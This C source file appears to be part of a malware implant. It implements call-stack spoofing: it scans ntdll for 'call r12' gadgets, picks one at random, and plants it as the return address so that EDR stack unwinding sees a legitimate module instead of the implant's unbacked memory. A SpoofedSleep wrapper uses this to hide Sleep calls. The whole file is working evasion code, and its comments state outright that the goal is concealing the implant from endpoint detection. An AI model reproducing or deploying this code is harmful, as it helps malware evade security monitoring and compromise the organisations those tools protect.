/**
 * Call-stack spoofing for indirect/API calls.
 *
 * EDRs unwind the call stack of frequently-hooked functions (e.g. Sleep) to
 * find the caller. By planting a "call r12" gadget from ntdll as the return
 * address, the stack unwinds through a legitimate module before reaching our
 * trampoline, hiding the implant's non-backed RX/RW frame.
 */

#include "callstack.h"
#include <string.h>

#define MAX_GADGETS 32

static PVOID g_pGadget = NULL;
static PVOID g_pGadgets[MAX_GADGETS];
static DWORD g_dwGadgetCount = 0;

// Scan executable sections of a module for a byte pattern, collecting up to
// dwMax matches.
static DWORD FindGadgets(PBYTE pModule, const BYTE* pPattern, SIZE_T nPatternLen,
                         PVOID* pOut, DWORD dwMax) {
    if (!pModule || !pPattern || nPatternLen == 0 || !pOut || dwMax == 0) return 0;

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pModule;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return 0;

    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pModule + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return 0;

    DWORD dwFound = 0;
    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);
    for (INT i = 0; i < pNt->FileHeader.NumberOfSections && dwFound < dwMax; i++) {
        if (!(pSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;

        PBYTE   pBase = pModule + pSec[i].VirtualAddress;
        SIZE_T  nSize = pSec[i].Misc.VirtualSize;
        if (nSize < nPatternLen) continue;

        for (SIZE_T j = 0; j <= nSize - nPatternLen; j++) {
            if (!memcmp(pBase + j, pPattern, nPatternLen)) {
                pOut[dwFound++] = (PVOID)(pBase + j);
                if (dwFound >= dwMax) break;
            }
        }
    }
    return dwFound;
}

BOOL InitCallStackSpoofing(VOID) {
    if (g_pGadget) return TRUE;

    PBYTE pNtdll = (PBYTE)GetModuleHandleA("ntdll.dll");
    if (!pNtdll) return FALSE;

    // "call r12" = 41 FF D4; collect candidates and pick one at random so the
    // return address is not a fixed gadget across runs.
    BYTE gadget[] = { 0x41, 0xFF, 0xD4 };
    g_dwGadgetCount = FindGadgets(pNtdll, gadget, sizeof(gadget), g_pGadgets, MAX_GADGETS);
    if (g_dwGadgetCount == 0) return FALSE;

    DWORD dwPick = (GetTickCount() ^ (DWORD)((ULONG_PTR)pNtdll >> 4)) % g_dwGadgetCount;
    g_pGadget = g_pGadgets[dwPick];
    qSpoofGadget = g_pGadget;   // enables spoofed stacks in RunSyscall
    return TRUE;
}

VOID SpoofedSleep(DWORD dwMs) {
    if (!InitCallStackSpoofing()) {
        Sleep(dwMs);
        return;
    }

    Patch((PVOID)Sleep, 1, g_pGadget, (PVOID)(ULONG_PTR)dwMs);
}
